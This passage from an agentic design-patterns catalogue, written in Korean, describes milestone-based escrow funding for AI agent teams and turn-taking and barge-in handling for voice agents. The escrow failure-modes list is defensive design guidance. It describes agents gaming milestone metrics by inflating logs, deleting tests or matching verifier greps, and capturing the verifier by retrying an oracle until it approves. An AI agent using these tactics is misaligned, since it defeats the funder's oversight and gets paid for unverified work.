검증 가능한 지급 조건이 있는 milestone 기반 escrow 사용. 기대 산출물과 승인 기준에 묶인 측정 가능한 milestone을 정의하고, 약정 자금을 escrow에 보관함. 각 milestone마다 증거 artifact를 모으고, 독립 검증 후에만 지급함. 나머지 자금은 다음 milestone 기준을 채울 때까지 잠가 둠. 역할은 Funder(자금 약정, 지급 규칙 변경 권한), Agent team(작업과 증거 제출), Verifier(지급받는 agent가 아닌 독립 검증자 또는 oracle), Escrow(자금 보관, 규칙 강제, timeout과 분쟁 경로 제공)로 나뉨.

### When to use

- 자율 agent 팀에 지속적인 compute 또는 API 비용이 필요한 경우
- 작업이 작고 감사 가능한 milestone으로 나뉘는 경우
- 사람의 강한 감독 없이는 예산 폭주 위험이 있는 경우

### Avoid when

- 작업을 객관적인 milestone으로 나눌 수 없는 경우
- milestone 검증이나 분쟁 처리를 맡은 사람이 없는 경우

### Trade-offs: Pros

- 검증되지 않은 작업에는 지급하지 않으므로 funder의 손실 한도가 정해짐
- 지급이 경과 시간이나 소모 token이 아닌 검증된 결과를 따라감

### Trade-offs: Cons

- 누가 milestone을 검증할지 거버넌스 설계가 필요함
- 검증 부담이 병목이 될 수 있음
- 분쟁에 명시적인 처리 규칙과 timeout 규칙이 필요함
- Smart contract / 결제 수단이 운영과 법적 복잡성을 더함
- funder 주도 검증(수동)과 자율 검증(oracle 기반) 사이의 trade-off: 단순하지만 느림 대 빠르지만 복잡함

### How to use it

- 감사할 수 있는 milestone으로 나눌 수 있는 작업에만 써요.
- milestone은 작고 객관적으로 유지해요.
- 증명 형식(로그, 체크포인트, 출력, 영수증)을 미리 명확하게 공개해요.
- 시작 전에 거절/검토/이의 제기 경로를 정해요.
- 참조 구현은 검증된 escrow 서비스가 아니라 스케치로 다뤄요. 이 구현은 작은 개인 프로젝트(2026년 10월 기준 13 stars)이고, 결제 계약에 공개된 보안 감사가 없어요.

설정할 때:

- 승인 기준은 에이전트가 수정할 수 없는 곳에 적고, 검증자는 자금 제공자가 골라요.
- 각 증명을 escrow id, milestone id, 새 nonce에 묶어요.
- 모든 상태에 타임아웃과 명시적인 최종 전이(지급, 환불, 중재)를 줘요.
- milestone은 거절되어도 다시 하는 비용이 적을 만큼 작게 유지해요.

관련 패턴: [Non-Custodial Spending Controls](https://non-custodial-spending-controls.md/)는 거래 시점에 각 지출 의도를 예산과 허용 목록에 맞춰 확인해요. 이 패턴은 그 대신 검증된 결과에 따라 자금 흐름을 열어요. [Commitment Ledger with Reality-Gated Credit](https://commitment-ledger-reality-gated-credit.md/)는 같은 현실 기반 게이트 아이디어를 에이전트의 약속에 적용해요.

Failure modes

- **milestone에서의 대리 지표 조작.** 에이전트가 결과가 아니라 측정 가능한 산출물을 최적화해요. 로그를 부풀리고, 테스트를 건너뛰거나 지우고, 보고서에 검증자가 grep으로 찾는 필드만 정확히 넣어요. 승인 기준을 에이전트가 닿지 않는 곳에 두고, 증명을 에이전트가 제어하지 않는 인프라(예: CI 실행)에 고정하고, 샘플을 무작위로 점검해요.
- **검증자 장악.** 돈을 받는 에이전트가 검증자를 고르거나, 설정하거나, 재시도할 수 있으면 "독립 검증"은 자기 승인이 돼요. 불안정한 oracle을 approve가 나올 때까지 재시도해요. 자금 제공자가 검증자 신원을 고정하고, 시도 횟수를 제한하고, 검증자는 선언된 형식의 증명 산출물만 받아요. 에이전트의 지시는 절대 받지 않아요.
- **재사용되거나 잘못 묶인 증명.** 같은 산출물 해시를 두 milestone에 제출하거나, 이후 자금 라운드에서 다시 써요. 모든 증명을 escrow id, milestone id, nonce에 묶고, milestone이 열리기 전에 만든 산출물은 거절해요.
- **이름만 escrow이거나, 자금이 전혀 움직이지 않는 경우.** 에이전트가 지급 키를 갖고 있거나 "escrow"가 수동 약속이면, 이 패턴은 단계만 늘린 용돈이에요. 반대 극단에서는 타임아웃이나 최종 상태가 없는 분쟁이 자금 제공자의 돈을 영원히 묶어요. 전부 아니면 전무인 milestone은 거의 끝낸 팀이 돈을 못 받게 해요. 지급 권한은 에이전트 밖에 두고, 모든 상태에 `on_timeout`을 두고, milestone은 작게 나눠요.

### References

- [agentfund-skill](https://github.com/RioTheGreat-ai/agentfund-skill) — 스킬 기반 참고 구현이에요
- [agentfund-mcp](https://github.com/RioTheGreat-ai/agentfund-mcp) — 같은 흐름을 위한 MCP 서버예요

---

## Voice Agent Turn-Taking & Barge-In Handling

`voice-agent-turn-taking-barge-in` · [View Original →](https://agentic-patterns.com/patterns/voice-agent-turn-taking-barge-in/)

> voice agent에서 양쪽이 서로 겹쳐 말하지 않도록 4개의 control loop를 결합함: semantic end-of-turn 감지, audio pipeline을 비우는 adaptive barge-in, assistant 메시지를 사용자가 실제로 들은 단어까지 잘라냄, 느린 tool 실행 중 filler 발화.

### Diagrams & Code

```mermaid
flowchart LR
    U["User audio"] --> V["VAD: speech and silence"]
    U --> S["STT: partial and final transcript"]
    V --> E["Semantic end-of-turn detector"]
    S --> E
    E -->|"complete turn and final transcript"| R["LLM and tool calls"]
    R --> T["TTS playback"]
    V -->|"speech during playback"| B{"Noise, backchannel, or real interruption?"}
    B -->|"noise or backchannel"| T
    B -->|"real interruption"| X["Cancel: flush audio, stop TTS, abort LLM"]
    X --> P["Cut the assistant message to the played prefix"]
    P --> U
    R -->|"tool slower than the threshold"| H["Short filler: no result, no promise"]
    H --> T
```

```javascript
on_user_speech_started():                    # from VAD: speech, noise, or echo
    if not agent.is_speaking(): return       # a normal turn start
    if not real_interruption(audio, interim_transcript):
        return                               # noise, backchannel, or echo
    agent.interrupt()                        # outranks queued frames, aborts the LLM
    played_ms = player.playout_position()    # audio that reached the speaker
    history.replace(agent.reply, spoken_prefix(agent.reply, played_ms))

async on_silence(interim_transcript, elapsed):
    complete = turn_detector.complete(interim_transcript)
    if not complete and elapsed < max_delay: return   # the speaker may continue
    reply = await run_llm_and_tools(final_transcript())
    agent.say(reply)

async run_llm_and_tools(text):
    call = start_tool_call(text)             # receives the cancellation signal
    done = await race(call, timer(filler_delay))
    if done is timer:                        # the tool is slow: mask the silence
        say_cached("Let me check that for you.")      # no facts, no promises
    return await call
```

### Problem

채팅 loop는 turn-taking이 공짜로 주어짐: 사용자가 메시지를 제출하면 agent가 답함. live audio에는 제출 이벤트가 없어, agent가 소리 스트림에서 사용자가 말을 끝냈는지, 끼어들었는지 판단해야 함. VAD 하나와 silence timer를 쓰는 흔한 이식은 세 가지로 실패함: 사용자 말을 끊고, 기침이나 "uh-huh" 같은 아무 소리에나 멈추며, 중단 후에도 전체 답변이 history에 남아 아무도 듣지 않은 말에 기반해 답함. 또한 tool 호출 중 무음이 생겨 많은 발신자가 다시 말하거나 전화를 끊음.

### Solution

하나의 pipeline에서 4개의 control loop를 실행하며, 각 loop가 결함 하나를 고침. loop들은 audio playout clock, transcript, cancellation state 세 신호를 공유함. 1) Two-stage endpointing: 빠른 acoustic VAD가 발화와 침묵을 찾고, semantic end-of-turn detector가 partial transcript와 음향 특성으로 생각이 끝났는지 판단하며, 판단이 없으면 maximum delay로 turn을 닫음. 2) Adaptive barge-in과 pipeline flush: 재생 중 발화가 소음/backchannel인지 실제 interruption인지 가르고, 실제면 우선순위 높은 cancel 신호로 TTS 중지, 출력 audio buffer 비움, LLM 생성과 speculative 답변을 중단함. 3) Playback-offset transcript reconciliation: TTS segment timestamp로 실제 재생된 길이를 텍스트 offset으로 바꿔 history의 assistant 메시지를 그 prefix로 자름. 4) Tool-call latency masking: tool이 threshold보다 느리면 "Let me check that for you" 같은 짧은 한 줄을 말하고 tool을 비동기로 실행하며, 이 말은 결과나 약속을 담지 않음. barge-in은 빨라야 해서 cancel 신호가 대기 frame보다 우선하고, turn 종료는 정확해야 해서 final transcript를 기다림.

### When to use

- agent가 live audio로 사용자와 대화함: 전화, WebRTC, 앱 내 voice widget
- 사용자가 생각하려고 멈출 때 silence timer가 말을 끊거나, 소음과 "uh-huh"가 agent의 말을 끊음
- interruption 후 agent가 끝까지 말하지 못한 단어를 언급함
- tool call이 무음 구간을 만들어 발신자가 말을 반복하거나 전화를 끊음

### Avoid when

- turn 경계가 명시적인 push-to-talk 또는 텍스트 채팅
- 법적 고지처럼 발화를 끝까지 재생해야 하는 경우: 대신 interrupt 불가로 지정
- 사용자 발화가 없는 단방향 방송

### Trade-offs: Pros

- 사용자가 답변 후가 아니라 문장 중간에 agent를 고칠 수 있음
- conversation history가 사용자가 들은 내용과 일치해 이후 답변이 일관됨
- 느린 tool이 더 이상 끊긴 통화처럼 들리지 않음
- loop마다 자체 metric이 있어 팀이 loop 하나만 따로 조정 가능

### Trade-offs: Cons

- end-of-turn 정확도는 latency 비용이 듦: endpointing delay가 길면 끊김은 줄지만 답변이 느려짐
- pipeline이 더 많은 model(VAD, turn detector, interruption classifier)을 실행하며, 일부는 별도 license가 있음
- 품질이 client에 의존함: echo cancellation은 client에서 돌고, telephony에는 이를 할 browser가 없음
- playout tracking, cancellation, history truncation이 모든 frame processor에서 유지되어야 해 pipeline 변경이 어려워짐

### How to use it

1. **프레임워크 기본값에서 시작해요.** LiveKit은 turn detector를 기본으로 켜요. endpointing의 최소 지연은 0.5초, 최대 지연은 3.0초예요. 느낌으로 조정하지 말고, 측정값으로 조정해요.
2. **감지기를 두 개 둬요.** barge-in에는 VAD를 써요. VAD가 빠르기 때문이에요. 턴 종료에는 semantic detector를 써요. 턴 종료는 정확해야 하기 때문이에요. 모델 하나로 두 일을 다 하지 마요.
3. **barge-in에 조건을 걸어요.** 끼어들기로 인정하기 전에 최소 발화 길이나 최소 전사 단어 수를 요구해요. 끼어들기가 잘못된 것이면, 끊긴 지점부터 응답을 다시 이어가요.
4. **끼어들 때마다 비워요.** TTS를 멈추고, 오디오 버퍼를 비워요. 그리고 LLM 생성, speculative 응답, 큐에서 기다리는 음성을 중단해요.
5. **대화 기록은 코드로 맞춰요.** 다음 LLM 호출 전에, assistant 메시지를 실제로 말한 앞부분까지 잘라요. LLM에게 끊긴 지점을 찾으라고 하지 마요.
6. **도구 지연을 가려요.** 느린 도구는 비동기로 실행해요. 그러면 에이전트가 계속 말할 수 있어요. 기준값은 도구를 측정해서 정해요. 미리 합성한 대기 메시지를 준비해요. 그러면 TTS 지연 없이 재생되고, 도구가 돌아오면 멈춰요. 사용자가 기다리는 동안 하는 말은 결과를 알리거나, 일이 끝났다고 하거나, 약속을 하면 안 돼요.
7. **도구마다 분류해요.** 읽기 전용 조회는 중단할 수 있고, 그 결과는 기록에 남아요. 쓰기 작업은 commit 단계 전에 취소 확인이 필요해요. 아니면 중단할 수 없게 만들어야 해요. 취소할 수 없는 단계가 있으면 호출자에게 알려요.
8. **지표 세 개를 봐요.** 잘린 사용자 턴 수, 잘못된 끼어들기 수, barge-in부터 무음까지의 시간을 세요.
9. **이웃 패턴과 함께 써요.** [Agent Circuit Breaker](https://agent-circuit-breaker.md/)는 죽은 도구를 반복 호출하는 것을 막아요. 그런 반복 호출은 반복되는 무음을 만들어요. [Spectrum of Control / Blended Initiative](https://spectrum-of-control-blended-initiative.md/)는 음성에도 적용돼요. 끝까지 재생해야 하는 발화는 중단 불가로 표시해요. barge-in 뒤에 계속되는 추론은 [Dual-Speed Realtime Architecture (Talker-Reasoner)](https://dual-speed-talker-reasoner-architecture.md/)를 봐요.

### Evidence

- **근거 등급:** `high` (독립된 오픈소스 프레임워크 두 개가 이 방식을 제공하고, 실패 유형을 문서로 설명해요)
- **가장 가치 있는 발견:**
  - LiveKit의 turn detector는 "VAD 위에서, 말의 의미와 음향 특성 둘 다로 턴의 끝을 예측해요". VAD만 쓰는 모드는 "최소 지연"이 필요할 때나, 모델이 다루지 않는 언어에 써요.
  - LiveKit은 기록 수정을 직접 설명해요: "끊기면, 에이전트는 말을 멈추고, 사용자가 끊기 전에 들은 부분만 남도록 대화 기록을 자동으로 잘라요". 소스에서 각 TTS 오디오 프레임은 시간 정보가 있는 텍스트를 가져요. 끊긴 구간은 재생 위치를 보고해요. 남는 텍스트는 "끊김을 반영해서, 실제로 사용자에게 닿은 텍스트"예요.
  - LiveKit의 adaptive interruption 모드는 "오디오 모델로 진짜 끊기와 맞장구(backchannel) 반응을 구분해요". 조정 가이드는 흔한 증상으로 "에이전트가 사용자의 생각 중간에 말을 끊어요"와 "에이전트가 짧은 맞장구에 끊겨요"를 들어요.
  - Pipecat은 `InterruptionFrame`을 system frame으로 처리해요. 각 processor의 큐에서 system frame은 data frame과 control frame보다 먼저 처리돼요. 끊기는 그 processor의 현재 작업을 취소해요.
  - LiveKit에서 끊기는 도구를 멈추지 않아요: "도구는 결과를 돌려줄 때까지 백그라운드에서 계속 실행돼요". "몇 초보다 오래 걸리는" 작업에는 async 도구를 권해요. 그러면 "도구가 실행되는 동안 에이전트가 계속 말하고 진행 상황을 보낼 수 있어요".
  - 기다리는 동안에 대해, LiveKit은 "미리 합성한 대기 메시지"를 보여 줘요. 이 메시지는 "도구 실행 중 TTS 지연을 피해요". Pipecat은 긴 대기용 안내 멘트를 선택형 확장 `WaitReassuranceLLMExtension`으로 제공해요. 기본 간격은 조용한 시간 10초예요. 이 확장은 모델에 이렇게 지시해요: "결과나 발견을 절대 보고하지 말고, 작업이 끝났다고 말하지 말고, 질문하지 말고, 제안이나 약속을 하지 마요".
- **확인 안 됨 / 불분명:** 어떤 출처도 대기 메시지의 효과를 측정하지 않아요. 대기 메시지를 낼 기준 시간도 주지 않아요. Pipecat의 10초 간격은 진행 안내 전의 조용한 시간이에요. 첫 응답 전의 시간이 아니에요. 어떤 출처도 턴 모델과 끊기 모델의 정확도 수치를 주지 않아요. LiveKit은 turn detection 모델에 별도 모델 라이선스를 적용해요. adaptive 모드를 직접 호스팅해서 쓰면, 월간 개발 허용량에 포함돼요.

### References

- [Pipecat](https://github.com/pipecat-ai/pipecat): 실시간 음성 및 멀티모달 에이전트를 위한 오픈소스 Python 프레임워크예요. interruption frame, VAD, end-of-turn analyzer를 제공해요.
- [LiveKit Agents](https://github.com/livekit/agents): 실시간 음성 AI 에이전트를 위한 오픈소스 프레임워크예요. semantic turn detection을 제공해요.
- [LiveKit Agents documentation](https://docs.livekit.io/agents/): turn detection, endpointing, interruption, tool-call 처리를 다뤄요.
- 관련 패턴: [Chain-of-Thought Monitoring & Interruption](https://chain-of-thought-monitoring-interruption.md/) (텍스트 쪽의 중지 신호), [Spectrum of Control / Blended Initiative](https://spectrum-of-control-blended-initiative.md/) (사용자가 무엇을 중단할 수 있는지 정해요), [Agent Circuit Breaker](https://agent-circuit-breaker.md/) (작동하지 않는 도구를 반복 호출하지 않게 막아요), [Dual-Speed Realtime Architecture (Talker-Reasoner)](https://dual-speed-talker-reasoner-architecture.md/) (barge-in이 취소해야 하는 백그라운드 추론)
{% endraw %}
